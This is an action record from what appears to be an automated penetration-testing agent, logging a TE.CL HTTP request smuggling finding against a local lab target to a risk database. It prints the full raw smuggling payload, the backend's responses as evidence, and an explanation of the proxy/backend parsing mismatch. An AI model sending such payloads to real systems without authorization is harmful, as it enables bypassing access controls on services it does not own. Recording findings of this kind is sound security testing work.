# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 上报TE.CL请求走私漏洞留档

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 风险库写入","directly_call_identifier":"tecl_smuggling_risk","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"原始 socket 同连接发送 TE.CL 包，后端返回三个独立响应：POST / -\u003e 405 METHOD NOT ALLOWED; GET /admin -\u003e 404 NOT FOUND; GET / -\u003e 302 FOUND (Location: /login)。证明前缀 GET /admin 被后端作为独立请求解析，TE.CL 走私利用性确证。","parameter":"Content-Length, Transfer-Encoding","payload":"POST / HTTP/1.1\r\nHost: 127.0.0.1:32854\r\nContent-Length: 5\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nGET /admin HTTP/1.1\r\nHost: 127.0.0.1:32854\r\n\r\nGET / HTTP/1.1\r\nHost: 127.0.0.1:32854\r\n\r\n","severity":"high","summary":"前端代理 mitmproxy 6.0.2 与后端 Apache/2.4.67 (Debian) 对 TE.CL 请求解析不一致：前端按 Transfer-Encoding: chunked 处理，后端按 Content-Length: 5 截断。同一 TCP 连接发送 CL:5+TE:chunked+0\\r\\n\\r\\nGET /admin HTTP/1.1\\r\\n\\r\\n 紧跟正常 GET / 时，后端将前缀 GET /admin 解析为独立请求并返回 404，证明请求走私可利用，可绕过前端访问控制或访问内部端点。","target":"http://127.0.0.1:32854/","title":"TE.CL 请求走私漏洞 / TE.CL HTTP Request Smuggling","type":"http-smuggling"},"human_readable_thought":"上报TE.CL请求走私漏洞留档","identifier":"tecl_smuggling_risk","next_movements":[{"id":"tecl_raw_socket_test","op":"done"}],"server_name":""}
```

